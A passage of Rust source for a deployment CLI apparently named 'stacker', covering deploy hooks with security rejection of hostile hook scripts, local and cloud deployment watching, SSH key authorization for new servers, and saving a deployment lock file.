            dockerfile_path.display()
        );
    }
    eprintln!("  Compose file: {}", compose_path.display());
    if let Some(environment) = &selected_environment {
        eprintln!(
            "  Environment: {} -> Target: {}",
            environment, deploy_target
        );
    }

    let config_bundle = if matches!(deploy_target, DeployTarget::Cloud | DeployTarget::Server) {
        // Bind-mount config files and the env file are not environment-specific,
        // so bundle them on every cloud/server deploy. When no environment profile
        // is selected, use a synthetic "default" namespace for the bundle output;
        // this namespace is flagged so it never leaks as the deploy environment.
        let synthesized_environment = selected_environment.is_none();
        let bundle_env = selected_environment.as_deref().unwrap_or("default");
        // Compose paths are project-root-relative for every compose: the remote
        // compose runs from the project root, and the env_file preflight above
        // resolves from there too. A user-supplied compose in a subdirectory
        // that still uses compose-relative paths gets an error naming the
        // root-relative path to write (see `compose_relative_conflict`).
        let reference_base: PathBuf = project_dir.to_path_buf();
        // Cloud/server deploys always run the status-panel agent, so put project
        // services on the agent's shared network for reachability.
        let mut bundle = build_config_bundle(
            project_dir,
            bundle_env,
            &compose_path,
            config.env_file.as_deref(),
            &reference_base,
            true,
        )?;
        bundle.synthesized_environment = synthesized_environment;
        eprintln!("  Config bundle: {}", bundle.archive_path.display());
        for file in &bundle.manifest.files {
            eprintln!(
                "    Config file: {} -> {}",
                file.source_path, file.destination_path
            );
        }
        Some(bundle)
    } else {
        None
    };

    // 5c. Report hooks (dry-run)
    if dry_run {
        if let Some(ref pre_build) = config.hooks.pre_build {
            eprintln!("  Hook (pre_build): {}", pre_build.display());
        }
        if let Some(ref post_deploy) = config.hooks.post_deploy {
            eprintln!("  Hook (post_deploy): {}", post_deploy.display());
        }
        if let Some(ref on_failure) = config.hooks.on_failure {
            eprintln!("  Hook (on_failure): {}", on_failure.display());
        }
    }

    if run_generate {
        step_completed(DeployStep::Generate);
    }

    // 6. Deploy
    let context = DeployContext {
        config_path: config_path.clone(),
        compose_path: compose_path.clone(),
        project_dir: project_dir.to_path_buf(),
        dry_run,
        image: config
            .deploy
            .cloud
            .as_ref()
            .and_then(|cloud| cloud.install_image.clone()),
        project_name_override: remote_overrides.project_name.clone(),
        key_name_override: remote_overrides.key_name.clone(),
        key_id_override: remote_overrides.key_id,
        server_name_override: remote_overrides.server_name.clone().or(lock_server_name),
        runtime: runtime.to_string(),
        config_bundle,
        managed_proxy_feature_enabled: true,
        force_new,
    };

    let origin_trusted = config.is_trusted();

    // 6a. Execute pre-build hook (always runs locally — builds happen locally).
    if !dry_run && run_pre_build {
        step_started(DeployStep::PreBuild);
        run_hook(
            executor,
            project_dir,
            &config.hooks.pre_build,
            "pre_build",
            hook_policy,
            origin_trusted,
        )?;
        step_completed(DeployStep::PreBuild);
    }

    // 6b. Deploy — one atomic step (see DeployStep docs).
    let deploy_result = if run_deploy_step {
        step_started(DeployStep::Deploy);
        let result = strategy.deploy(&config, &context, executor);
        if result.is_ok() {
            step_completed(DeployStep::Deploy);
        }
        result
    } else {
        eprintln!("  Deploy step skipped (not selected)");
        Ok(DeployResult {
            target: deploy_target,
            message: "Deploy step skipped (not selected)".to_string(),
            server_ip: None,
            deployment_id: None,
            project_id: None,
            server_name: None,
        })
    };

    // Hooks that reference application binaries (post_deploy, on_failure)
    // only make sense for local deploys. For cloud/server deploys, the app
    // runs on the remote host — running the hook locally would fail with
    // "command not found" and is a security concern (arbitrary remote exec).
    let is_remote = matches!(deploy_target, DeployTarget::Cloud | DeployTarget::Server);

    match deploy_result {
        Ok(result) => {
            // 6c. Execute post-deploy hook on success.
            //
            // Phase 6b split: distinguish security REJECTION from runtime
            // FAILURE. A rejection (path traversal, malicious content,
            // untrusted origin) must fail the deploy — otherwise a hostile
            // stacker.yml can silently succeed while the tell-tale WARN
            // scrolls off the terminal. A clean-content hook that just
            // exits non-zero at runtime stays best-effort (WARN + Ok).
            if !dry_run && run_post_deploy {
                step_started(DeployStep::PostDeploy);
                if is_remote {
                    if config.hooks.post_deploy.is_some() {
                        eprintln!("  ℹ post_deploy hook skipped — hooks run locally and cannot reach the remote host.");
                    }
                } else {
                    match run_hook(
                        executor,
                        project_dir,
                        &config.hooks.post_deploy,
                        "post_deploy",
                        hook_policy,
                        origin_trusted,
                    ) {
                        Ok(()) => {}
                        Err(err @ CliError::HookRejected { .. }) => {
                            eprintln!("  [ERROR] {}", err);
                            return Err(err);
                        }
                        Err(err) => {
                            eprintln!("  [WARN] post_deploy hook failed: {}", err);
                        }
                    }
                }
                step_completed(DeployStep::PostDeploy);
            }
            Ok(result)
        }
        Err(err) => {
            // 6d. Execute on-failure hook.
            //
            // Phase 6b: runtime failure of on_failure is a WARN and the
            // original deploy error is preserved. Security rejection of
            // on_failure is escalated by chaining the rejection reason
            // into the returned error, so the operator sees BOTH the
            // primary cause AND the fact that a hostile cleanup script
            // was refused.
            if !dry_run && !is_remote {
                match run_hook(
                    executor,
                    project_dir,
                    &config.hooks.on_failure,
                    "on_failure",
                    hook_policy,
                    origin_trusted,
                ) {
                    Ok(()) => {}
                    Err(hook_err @ CliError::HookRejected { .. }) => {
                        let rejection_text = format!("{}", hook_err);
                        eprintln!("  [ERROR] {}", rejection_text);
                        let chained = match err {
                            CliError::DeployFailed { target, reason } => CliError::DeployFailed {
                                target,
                                reason: format!("{}\n\n{}", reason, rejection_text),
                            },
                            CliError::StackerUnreachable {
                                target,
                                base_url,
                                reason,
                            } => CliError::StackerUnreachable {
                                target,
                                base_url,
                                reason: format!("{}\n\n{}", reason, rejection_text),
                            },
                            other => CliError::DeployFailed {
                                target: crate::cli::config_parser::DeployTarget::Local,
                                reason: format!("{}\n\n{}", other, rejection_text),
                            },
                        };
                        return Err(chained);
                    }
                    Err(hook_err) => {
                        eprintln!("  [WARN] on_failure hook also failed: {}", hook_err);
                    }
                }
            }
            Err(err)
        }
    }
}

impl CallableTrait for DeployCommand {
    fn call(&self) -> Result<(), Box<dyn std::error::Error>> {
        if let Some(service) = &self.service {
            return self.deploy_single_service(service);
        }

        if self.plan {
            return crate::console::commands::cli::deployment::run_remote_deployment_plan(
                None,
                crate::services::DeployPlanOperation::Deploy,
                None,
                None,
                None,
            );
        }

        if let Some(fingerprint) = self.apply_plan.as_deref() {
            let project_dir = std::env::current_dir()?;
            let config_path = project_dir.join("stacker.yml");
            let config = StackerConfig::from_file(&config_path)?
                .with_resolved_deploy_target(None)
                .map_err(|e| CliError::ConfigValidation(format!("Invalid stacker.yml: {}", e)))?;
            let ctx = crate::cli::runtime::CliRuntime::new("deploy apply-plan")?;
            let validated_plan = ctx.block_on(async {
                let base_url =
                    crate::console::commands::cli::status::resolve_stacker_base_url(&ctx.creds);
                crate::console::commands::cli::deployment::fetch_remote_deployment_plan(
                    &project_dir,
                    &config,
                    &base_url,
                    &ctx.client,
                    None,
                    crate::services::DeployPlanOperation::Deploy,
                    None,
                    None,
                    Some(fingerprint),
                )
                .await
            })?;
            if !validated_plan.has_changes {
                println!(
                    "Plan already satisfied for {}. Nothing to apply.",
                    validated_plan.deployment_hash
                );
                return Ok(());
            }
        }

        let project_dir = std::env::current_dir()?;
        let executor = ShellExecutor;

        // Merge CLI --notify flag with hooks.notify from stacker.yml
        let should_notify = self.notify || {
            let config_path = project_dir.join(self.file.as_deref().unwrap_or("stacker.yml"));
            StackerConfig::from_file(&config_path)
                .map(|c| c.hooks.notify)
                .unwrap_or(false)
        };

        // Build remote overrides from CLI flags
        let remote_overrides = RemoteDeployOverrides {
            project_name: self.project_name.clone(),
            key_name: self.key_name.clone(),
            key_id: self.key_id,
            server_name: self.server_name.clone(),
            server_host: self.server_host.clone(),
            server_user: self.server_user.clone(),
            server_ssh_key: self.server_ssh_key.clone(),
        };

        // ── Spinner while deploying ──────────────────
        let spin = progress::deploy_spinner("starting...");

        let steps = StepSelection::from_cli(self.only_step.as_deref(), self.from_step.as_deref())
            .map_err(CliError::ConfigValidation)?;
        let result = run_deploy_for_environment_with_policy(
            &project_dir,
            self.file.as_deref(),
            self.target.as_deref(),
            self.environment.as_deref(),
            self.dry_run,
            self.force_rebuild,
            self.force_new,
            &executor,
            &remote_overrides,
            &self.runtime,
            self.hook_policy(),
            steps,
        );

        let result = match result {
            Ok(result) => {
                // A local deploy that is about to be health-checked gets its
                // verdict from the readiness check (BUGS.md #50): this spinner
                // reports the mechanical step, not a success the check has
                // not confirmed yet.
                let verdict_from_readiness = matches!(result.target, DeployTarget::Local)
                    && !self.dry_run
                    && self.watch != Some(false);
                if verdict_from_readiness {
                    progress::finish_success(&spin, "docker compose accepted the files");
                } else {
                    progress::finish_success(&spin, &result.message);
                }
                result
            }
            Err(err) => {
                progress::finish_error(&spin, &format!("{}", err));
                if should_notify {
                    let name = self.project_name.clone().unwrap_or_else(|| {
                        project_dir
                            .file_name()
                            .unwrap_or_default()
                            .to_string_lossy()
                            .to_string()
                    });
                    notify::deploy_notify(false, &name);
                }
                if let CliError::LoginRequired { .. } = &err {
                    eprintln!("\nHint: run `stacker login` and retry deploy.");
                }
                print_ai_deploy_help(&project_dir, self.file.as_deref(), &err);
                return Err(Box::new(err));
            }
        };

        if let Some(ip) = &result.server_ip {
            eprintln!("  Server IP: {}", ip);
        }

        // ── Post-deploy progress tracking ────────────
        if self.dry_run {
            return Ok(());
        }
        // No deployment was initiated (step selection without `deploy`) —
        // there is nothing to watch and no lock to save.
        if !steps.runs(DeployStep::Deploy) {
            return Ok(());
        }

        // Resolve whether to watch: explicit flag > auto-detect
        let should_watch = self.watch.unwrap_or_else(|| {
            // Auto: watch for cloud remote deploys, health-check for local
            matches!(result.target, DeployTarget::Cloud | DeployTarget::Server)
                && (result.deployment_id.is_some() || result.project_id.is_some())
        });

        let mut watch_outcome = DeploymentWatchOutcome::Unknown;

        match result.target {
            DeployTarget::Local => {
                // Always do a quick health check for local deploy unless --no-watch
                let readiness = if self.watch != Some(false) {
                    watch_local_containers(
                        &project_dir,
                        self.file.as_deref(),
                        self.target.as_deref(),
                    )?
                } else {
                    DeploymentWatchOutcome::Unknown
                };

                // The readiness result decides the headline (BUGS.md #50): a
                // stack whose containers never became ready is a failed
                // deploy, and what follows is how to see why — not an
                // invitation to deploy somewhere else.
                if matches!(readiness, DeploymentWatchOutcome::LocalNotReady) {
                    watch_outcome = readiness;
                } else {
                    if matches!(readiness, DeploymentWatchOutcome::Completed) {
                        eprintln!("  ✓ {}", result.message);
                    }

                    // Show platform features available to the user
                    let creds_path = std::env::var("XDG_CONFIG_HOME")
                        .map(std::path::PathBuf::from)
                        .or_else(|_| {
                            std::env::var("HOME")
                                .map(|h| std::path::PathBuf::from(h).join(".config"))
                        })
                        .map(|b| b.join("stacker/credentials.json"))
                        .unwrap_or_default();
                    let logged_in = std::env::var("STACKER_TOKEN").is_ok() || creds_path.exists();

                    if !logged_in {
                        eprintln!(
                            "\n  Create a free account to deploy anywhere:\n    \
                             stacker login\n    \
                             (Free tier: 20 deploys/mo, 1 cloud provider — no credit card)"
                        );
                    } else {
                        eprintln!(
                            "\n  Deploy to production:\n    \
                             stacker config setup cloud    (Hetzner $4/mo, 5 min setup)\n    \
                             stacker deploy --target cloud"
                        );
                    }
                }
            }
            DeployTarget::Cloud | DeployTarget::Server if should_watch => {
                // Save SSH keypair early — ensures key is on disk even if
                // Ansible provisioning fails (e.g. nginx_proxy_manager port-conflict bug),
                // so the user can always SSH into the created server.
                self.save_local_backup_keypair_early(&result);
                watch_outcome = watch_cloud_deployment(&result, self.force_new)?;
            }
            _ => {}
        }

        let should_fetch_remote_details =
            !matches!(watch_outcome, DeploymentWatchOutcome::Failed(_));

        // ── Deployment lock: persist deployment context ──
        // Only a deployment that didn't fail claims the active target — a
        // failed watch must not redirect `logs`/`status` away from a working
        // deployment.
        let mark_active = !matches!(watch_outcome, DeploymentWatchOutcome::Failed(_));
        self.save_deployment_lock(
            &project_dir,
            &result,
            should_fetch_remote_details,
            mark_active,
        )?;
        // Authorize the local backup key whenever the server was created, even if
        // the deployment watch reported failure (e.g. nginx_proxy_manager port
        // conflict). A failed post-create step is exactly when the user needs SSH
        // access, so this must NOT be gated behind should_fetch_remote_details.
        // install_cloud_backup_key internally guards on server IP + active key.
        if should_install_cloud_backup_key(&result, self.dry_run) {
            self.install_cloud_backup_key(&result, &project_dir)?;
        }

        // ── Verdict: exit code and notification follow the real outcome ──
        // Previously this was an unconditional `deploy_notify(true)` + `Ok(())`,
        // so a deployment the watch had just seen end `paused`/`failed` still
        // exited 0 and reported success (BUGS.md §7). A watch that could not
        // determine an outcome stays `Unknown` and keeps the old behaviour —
        // we must not fail a deploy we simply couldn't observe.
        let project_name = self.project_name.clone().unwrap_or_else(|| {
            project_dir
                .file_name()
                .unwrap_or_default()
                .to_string_lossy()
                .to_string()
        });

        match &watch_outcome {
            DeploymentWatchOutcome::Failed(failure) => {
                let verdict = failure.summary();
                // stderr may be a pipe (CI/QA): the spinner is hidden there, so
                // print the verdict explicitly instead of relying on it.
                if progress::non_tty() {
                    eprintln!("\n  ✗ {}", verdict.replace('\n', "\n  "));
                }
                if should_notify {
                    notify::deploy_notify(false, &project_name);
                }
                return Err(Box::new(CliError::DeployFailed {
                    target: result.target.clone(),
                    reason: failure.reason(),
                }));
            }
            DeploymentWatchOutcome::LocalNotReady => {
                // The spinner already said it in a TTY; a piped run (CI/QA)
                // must see the verdict too, since indicatif is hidden there.
                if progress::non_tty() {
                    eprintln!(
                        "\n  ✗ Local deployment failed — containers never became ready.\n  \
                         See why with: stacker logs"
                    );
                }
                if should_notify {
                    notify::deploy_notify(false, &project_name);
                }
                return Err(Box::new(CliError::DeployFailed {
                    target: result.target.clone(),
                    reason: "containers never became ready — check `stacker logs`".to_string(),
                }));
            }
            DeploymentWatchOutcome::Completed => {
                if should_notify {
                    notify::deploy_notify(true, &project_name);
                }
            }
            DeploymentWatchOutcome::TimedOut => {
                if progress::non_tty() {
                    eprintln!(
                        "\n  ✗ Deploy request accepted, but the watch timed out before an \
                         outcome was reported — the deployment may still be running.\n  \
                         Run `stacker status --watch` to continue watching."
                    );
                }
                if should_notify {
                    notify::deploy_notify(false, &project_name);
                }
                return Err(Box::new(CliError::DeployFailed {
                    target: result.target.clone(),
                    reason: "watch timed out before a terminal status — run `stacker status --watch` to continue"
                        .to_string(),
                }));
            }
            DeploymentWatchOutcome::Unknown => {
                if should_notify {
                    notify::deploy_notify(true, &project_name);
                }
            }
        }

        Ok(())
    }
}

fn should_install_cloud_backup_key(result: &DeployResult, dry_run: bool) -> bool {
    !dry_run && result.target == DeployTarget::Cloud && result.project_id.is_some()
}

impl DeployCommand {
    /// Save the local backup SSH keypair to disk immediately after deployment,
    /// before watching for completion. This ensures the key is available even if
    /// Ansible provisioning fails (e.g. nginx_proxy_manager port-conflict bug),
    /// so the user can always SSH into the created server for manual troubleshooting.
    fn save_local_backup_keypair_early(&self, result: &DeployResult) {
        if !should_install_cloud_backup_key(result, self.dry_run) {
            return;
        }

        let Some(project_id) = result.project_id else {
            return;
        };

        let server = match fetch_server_for_project(
            project_id as i32,
            DeployTarget::Cloud,
            result.server_name.as_deref(),
            self.force_new,
        ) {
            Ok(Some(server)) => server,
            _ => return,
        };

        match crate::console::commands::cli::ssh_key::ensure_local_backup_keypair(server.id) {
            Ok(keypair) => {
                eprintln!(
                    "  ✓ Local SSH backup key saved: {}",
                    keypair.private_key_path.display()
                );
            }
            Err(err) => {
                eprintln!("  ⚠ Could not save local backup SSH key: {}", err);
            }
        }
    }

    /// Authorize an SSH key for the freshly created cloud server.
    ///
    /// Returns Err when no SSH access could be established. A cloud server
    /// you cannot log into is not a successful deploy: reporting success
    /// here is what let a broken Vault policy go unnoticed for days while
    /// every deploy printed a green checkmark (Sept 2026).
    /// A cloud deploy whose SSH access could not be *confirmed* must not report
    /// success. "Could not check" is not "checked and fine" — treating the two
    /// the same is what hid a broken Vault policy behind green checkmarks.
    /// Resolve the public key that `deploy.cloud.ssh_key` points at.
    ///
    /// Split out of `authorize_configured_user_key` so everything except the HTTP
    /// call is testable: config loading, target resolution, path expansion and the
    /// empty/missing cases are where this has actually gone wrong before.
    ///
    /// Returns `Ok(None)` when there is simply nothing to install — no config file,
    /// a config that will not parse, or no `deploy.cloud.ssh_key` set. Returns
    /// `Err` only when a key IS configured but cannot be used, because silently
    /// skipping a key the user explicitly asked for is the bug this whole path
    /// exists to fix.
    ///
    /// The config is loaded with an explicit `"cloud"` target on purpose. With
    /// `target: server` written in the file, `deploy.cloud` is the *inactive*
    /// section and its `${VAR}`s are deliberately left unresolved, so
    /// `cloud.ssh_key` would still read `${BASE_PATH}/...` and the `.pub` lookup
    /// would miss. See `config_parser::inactive_deploy_sections`.
    fn configured_user_public_key(
        config_path: &Path,
    ) -> Result<Option<(PathBuf, String)>, Box<dyn std::error::Error>> {
        if !config_path.exists() {
            return Ok(None);
        }

        let config = match StackerConfig::from_file_for_target(config_path, Some("cloud")) {
            Ok(config) => config,
            Err(err) => {
                // Not fatal: the deploy already succeeded using a config the CLI
                // parsed earlier, so a failure here is a re-read problem, not a
                // missing key.
                eprintln!(
                    "  note: could not re-read config for SSH key install: {}",
                    err
                );
                return Ok(None);
            }
        };

        let Some(key_path) = config
            .deploy
            .cloud
            .as_ref()
            .and_then(|cloud| cloud.ssh_key.as_ref())
        else {
            return Ok(None);
        };

        // `~` and `${VAR}` are already expanded by the loader; this handles the
        // home-relative form the same way build_deploy_form() does.
        let resolved = crate::cli::install_runner::resolve_ssh_key_path(key_path);
        let pub_path = PathBuf::from(format!("{}.pub", resolved.display()));

        let public_key = std::fs::read_to_string(&pub_path).map_err(|err| {
            format!(
                "deploy.cloud.ssh_key is set but its public key could not be read at \
             {}: {}. You would have no SSH access with that key.",
                pub_path.display(),
                err
            )
        })?;

        let public_key = public_key.trim().to_string();
        if public_key.is_empty() {
            return Err(format!(
                "deploy.cloud.ssh_key is set but {} is empty.",
                pub_path.display()
            )
            .into());
        }

        Ok(Some((pub_path, public_key)))
    }

    fn unverified_ssh_access(reason: &str) -> Box<dyn std::error::Error> {
        eprintln!(
            "  ✗ SSH access to the new server could not be verified: {}",
            reason
        );
        eprintln!("    The app may be running, but nothing confirmed you can log in,");
        eprintln!("    so this deploy is reported as failed rather than assumed good.");
        format!("SSH access could not be verified: {}", reason).into()
    }

    fn install_cloud_backup_key(
        &self,
        result: &DeployResult,
        project_dir: &Path,
    ) -> Result<(), Box<dyn std::error::Error>> {
        if result.target != DeployTarget::Cloud {
            return Ok(());
        }

        let Some(project_id) = result.project_id else {
            return Err(Self::unverified_ssh_access(
                "deployment returned no project ID",
            ));
        };

        let server = match fetch_server_for_project(
            project_id as i32,
            DeployTarget::Cloud,
            result.server_name.as_deref(),
            self.force_new,
        ) {
            Ok(Some(server)) => server,
            Ok(None) => {
                return Err(Self::unverified_ssh_access(
                    "server details are not available",
                ));
            }
            Err(err) => {
                return Err(Self::unverified_ssh_access(&format!(
                    "could not fetch server details: {}",
                    err
                )));
            }
        };

        if server
            .srv_ip
            .as_deref()
            .is_none_or(|ip| ip.trim().is_empty())
        {
            return Err(Self::unverified_ssh_access("server IP is not available"));
        }

        let (base_url, creds) = match resolve_saved_stacker_base_url("SSH backup key authorization")
        {
            Ok(values) => values,
            Err(err) => {
                return Err(Self::unverified_ssh_access(&format!(
                    "could not load credentials: {}",
                    err
                )));
            }
        };

        let rt = match tokio::runtime::Builder::new_current_thread()
            .enable_all()
            .build()
        {
            Ok(rt) => rt,
            Err(err) => {
                return Err(Self::unverified_ssh_access(&format!(
                    "failed to initialize runtime: {}",
                    err
                )));
            }
        };

        let client =
            StackerClient::new_for_target(&base_url, &creds.access_token, DeployTarget::Cloud);

        // The two keys are authorized INDEPENDENTLY. They are separate keys
        // going through the same endpoint, and the user's own key is most
        // needed exactly when the backup key failed — nesting it inside the
        // backup key's success arm meant a single failure silently cost the
        // user both (server 179).
        let backup = rt.block_on(
            crate::console::commands::cli::ssh_key::ensure_local_backup_key_authorized(
                &client, &server,
            ),
        );
        match &backup {
            Ok(auth) => {
                eprintln!("  ✓ Local SSH backup key authorized");
                eprintln!("    Key: {}", auth.private_key_path.display());
                eprintln!("    Public key: {}", auth.public_key_path.display());
                eprintln!("    Connect: {}", auth.ssh_command);
            }
            Err(err) => {
                eprintln!(
                    "  ✗ Local SSH backup key was not authorized for server {}.",
                    server.id
                );
                eprintln!("    Reason: {}", err);
                eprintln!(
                    "    Repair: stacker ssh-key inject --server-id {} --with-key <existing-private-key>",
                    server.id
                );
            }
        }

        // The user's own key from deploy.cloud.ssh_key goes through the SAME
        // endpoint — one call per key, appended idempotently over SSH (see
        // config/docs/SSH_KEY_LIFECYCLE.md). It deliberately does not ride on
        // the provider's ssh_keys field: that carries exactly one key, so a
        // newline-joined list was collapsed onto a single authorized_keys line
        // and only the first key stayed usable.
        let user_key = self.authorize_configured_user_key(&rt, &client, &server, project_dir);
        if let Err(err) = &user_key {
            eprintln!(
                "  ✗ Your SSH key was not authorized for server {}.",
                server.id
            );
            eprintln!("    Reason: {}", err);
        }

        // Fail if either key is missing: the app may be running, but a machine
        // the user cannot log into is not a successful deploy.
        if let Err(err) = backup {
            eprintln!("    The app may be running, but you cannot log in to the machine,");
            eprintln!("    so this deploy is reported as failed.");
            return Err(format!(
                "no SSH access was established for server {}: {}",
                server.id, err
            )
            .into());
        }
        user_key?;

        Ok(())
    }

    /// Authorize the user's own `deploy.cloud.ssh_key` on the new server.
    ///
    /// Uses the same `authorize-public-key` endpoint as the local backup key —
    /// one call per key, appended to authorized_keys idempotently over SSH.
    /// A key the user explicitly configured and cannot log in with is a failed
    /// deploy, so this propagates rather than warning.
    fn authorize_configured_user_key(
        &self,
        rt: &tokio::runtime::Runtime,
        client: &StackerClient,
        server: &crate::cli::stacker_client::ServerInfo,
        project_dir: &Path,
    ) -> Result<(), Box<dyn std::error::Error>> {
        let config_path = match &self.file {
            Some(file) => project_dir.join(file),
            None => project_dir.join("stacker.yml"),
        };

        let Some((pub_path, public_key)) = Self::configured_user_public_key(&config_path)? else {
            return Ok(());
        };

        match rt.block_on(client.authorize_ssh_public_key(server.id, &public_key, None, None)) {
            Ok(_) => {
                eprintln!("  ✓ Your SSH key authorized ({})", pub_path.display());
                Ok(())
            }
            Err(err) => Err(format!(
                "could not authorize your deploy.cloud.ssh_key on server {}: {}",
                server.id, err
            )
            .into()),
        }
    }

    /// Save deployment context to `.stacker/deployment.lock` after a deploy.
    ///
    /// For cloud deploys, tries to fetch the provisioned server's details from the
    /// Stacker API (IP, SSH user/port, server name) so that subsequent deploys can
    /// target the same server via the smart pre-check.
    ///
    /// When `--lock` is set, also writes the server details into `stacker.yml`.
    ///
    /// `mark_active` records this target in `.stacker/active-target`; it must
    /// be `false` when the deployment watch reported failure.
    fn save_deployment_lock(
        &self,
        project_dir: &Path,
        result: &DeployResult,
        fetch_remote_details: bool,
        mark_active: bool,
    ) -> Result<(), Box<dyn std::error::Error>> {
        // Build the initial lock from the deploy result
        let mut lock = match result.target {
            DeployTarget::Local => DeploymentLock::for_local(),
            DeployTarget::Server => {
                let mut l = DeploymentLock::from_result(result)
                    .with_project_name(self.project_name.clone());

                let config_path = match &self.file {
                    Some(f) => project_dir.join(f),
                    None => project_dir.join(DEFAULT_CONFIG_FILE),
                };
                if let Ok(config) = StackerConfig::from_file(&config_path) {
                    if l.project_name.is_none() {
                        let name = config
                            .project
                            .identity
                            .filter(|s| !s.is_empty())
                            .unwrap_or(config.name);
                        l = l.with_project_name(Some(name));
                    }

                    if let Some(ref server_cfg) = config.deploy.server {
                        if l.server_ip.is_none() {
                            l.server_ip = Some(server_cfg.host.clone());
                        }
                        if l.ssh_user.is_none() {
                            l.ssh_user = Some(server_cfg.user.clone());
                        }
                        if l.ssh_port.is_none() {
                            l.ssh_port = Some(server_cfg.port);
                        }
                        // `from_result` always initializes ssh_key to None —
                        // without this, every successful server deploy wrote
                        // ssh_key: null to the lock regardless of what was
                        // correctly configured/resolved in stacker.yml, so any
                        // later command that reads the *lock* (not
                        // stacker.yml) for connection details would fail SSH
                        // key auth. See GH issue #225.
                        if l.ssh_key.is_none() {
                            l.ssh_key = server_cfg.ssh_key.clone();
                        }
                    }
                }

                if fetch_remote_details {
                    if let Some(project_id) = result.project_id {
                        match fetch_server_for_project(
                            project_id as i32,
                            DeployTarget::Server,
                            result.server_name.as_deref(),
                            false,
                        ) {
                            Ok(Some(info)) => {
                                l = l.with_server_info(
                                    info.srv_ip.clone(),
                                    info.ssh_user.clone(),
                                    info.ssh_port.map(|p| p as u16),
                                    info.name.clone(),
                                    info.cloud_id,
                                );
                            }
                            Ok(None) => {}
                            Err(e) => {
                                eprintln!("  ⚠ Could not fetch server details: {}", e);
                            }
                        }
                    }
                }

                if l.server_name.is_none() {
                    if let Some(ref name) = result.server_name {
                        l.server_name = Some(name.clone());
                    }
                }

                l
            }
            DeployTarget::Cloud => {
                let mut l = DeploymentLock::from_result(result)
                    .with_project_name(self.project_name.clone());

                // If no --project flag, try to get the project name from config
                if l.project_name.is_none() {
                    let config_path = match &self.file {
                        Some(f) => project_dir.join(f),
                        None => project_dir.join(DEFAULT_CONFIG_FILE),
                    };
                    if let Ok(config) = StackerConfig::from_file(&config_path) {
                        // Prefer project.identity as the registered name, fall back to config name
                        let name = config
                            .project
                            .identity
                            .filter(|s| !s.is_empty())
                            .unwrap_or(config.name);
                        l = l.with_project_name(Some(name));
                    }
                }

                // Try to fetch provisioned server details from the Stacker API
                if fetch_remote_details {
                    if let Some(project_id) = result.project_id {
                        match fetch_server_for_project(
                            project_id as i32,
                            DeployTarget::Cloud,
                            result.server_name.as_deref(),
                            self.force_new,
                        ) {
                            Ok(Some(info)) => {
                                l = l.with_server_info(
                                    info.srv_ip.clone(),
                                    info.ssh_user.clone(),
                                    info.ssh_port.map(|p| p as u16),
                                    info.name.clone(),
                                    info.cloud_id,
                                );
                                if let Some(ref ip) = info.srv_ip {
                                    eprintln!(
                                        "  Server details: {} ({}@{}:{})",
                                        info.name.as_deref().unwrap_or("unnamed"),
                                        info.ssh_user.as_deref().unwrap_or("root"),
                                        ip,
                                        info.ssh_port.unwrap_or(22),
                                    );
                                }
                            }
                            Ok(None) => {
                                eprintln!(
                                    "  ℹ Server details not yet available (may still be provisioning)."
                                );
                            }
                            Err(e) => {
                                eprintln!("  ⚠ Could not fetch server details: {}", e);
                            }
                        }
                    }
                }

                // Fallback: if the API fetch didn't populate server_name,
                // use the name from the deploy form so subsequent deploys
                // can still find and reuse the server.
                if l.server_name.is_none() {
                    if let Some(ref name) = result.server_name {
                        l.server_name = Some(name.clone());
                    }
                }

                l
            }
        };

        // Always set project_name if available from CLI flag
        if self.project_name.is_some() {
            lock = lock.with_project_name(self.project_name.clone());
        }

        // BUGS.md #55: record the deployment hash in the lock — resolution
        // then needs no API lookup, and a human reading the file can pass it
        // straight to `--deployment`.
        if lock.deployment_hash.is_none() {
            if let Some(dep_id) = lock.deployment_id {
                if let Some(hash) = lookup_deployment_hash(dep_id) {
                    lock = lock.with_deployment_hash(Some(hash));
                }
            }
        }

        if matches!(result.target, DeployTarget::Cloud | DeployTarget::Server) {
            if let Ok(Some(creds)) = CredentialsManager::with_default_store().load() {
                lock = lock.with_stacker_email(creds.email.clone());
            }
        }

        // Save lockfile
        // Preserve the resume-progress slot recorded during this run: the lock
        // is rebuilt from the deploy result above and would otherwise clobber
        // it. Stamp the now-known deployment hash into the slot.
        if let Ok(Some(prev)) = DeploymentLock::load_for_target(project_dir, &lock.target) {
            if let Some(mut progress) = prev.progress {
                if progress.deployment_hash.is_none() {
                    progress.deployment_hash = lock.deployment_hash.clone();
                }
                lock.progress = Some(progress);
            }
        }

        match lock.save(project_dir) {
            Ok(path) => {
                eprintln!("  Deployment context saved to {}", path.display());
                // The lock is per-target and always saved (needed for SSH
                // recovery), but only a non-failed deployment claims the
                // active target.
                if mark_active {
                    if let Err(e) = DeploymentLock::write_active_target(project_dir, &lock.target) {
                        eprintln!("  ⚠ Failed to record active target: {}", e);
                    }
                }
            }
            Err(e) => {
                eprintln!("  ⚠ Failed to save deployment lock: {}", e);
            }
        }

        // If --lock flag is set, also update stacker.yml with server details
        if self.lock {
            let config_path = match &self.file {
                Some(f) => project_dir.join(f),
                None => project_dir.join(DEFAULT_CONFIG_FILE),
            };

            if lock.server_ip.is_some() && lock.server_ip.as_deref() != Some("127.0.0.1") {
                // Formatting-preserving edit: only deploy.server is touched, and
                // the file is read raw so ${VAR} placeholders are never resolved
                // into the written stacker.yml.
                match lock.persist_server_to_config(&config_path) {
                    Ok(_) => {
                        eprintln!(
                            "  ✓ stacker.yml updated with server details (backup: stacker.yml.bak)"
                        );
                        eprintln!("    Next deploy will target this server directly.");
                    }
                    Err(e) => {
                        eprintln!("  ⚠ Failed to update stacker.yml: {}", e);
                        eprintln!("    Run `stacker config lock` to retry.");
                    }
                }
            } else {
                eprintln!("  ℹ --lock: No remote server details to persist (local deploy or server IP not yet available).");
                eprintln!("    Run `stacker config lock` after the server is provisioned.");
            }
        }

        Ok(())
    }
}

// ── Fetch server details from Stacker API by project ID ──

/// Look up a deployment's hash (`deployment_<id>`) by its numeric id.
///
/// Best-effort: `None` when the API cannot be reached — resolution falls
/// back to the same lookup at command time. Used to record the hash in the
/// deployment lock (BUGS.md #55), so humans reading the file can pass it
/// straight to `--deployment`.
fn lookup_deployment_hash(deployment_id: i64) -> Option<String> {
    let (base_url, creds) = resolve_saved_stacker_base_url("deployment hash lookup").ok()?;
    let rt = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .ok()?;
    rt.block_on(async {
        let client = StackerClient::new(&base_url, &creds.access_token);
        match client.get_deployment_status(deployment_id as i32).await {
            Ok(Some(info)) => Some(info.deployment_hash),
            _ => None,
        }
    })
}

/// After a cloud deploy completes, look up the provisioned server's details
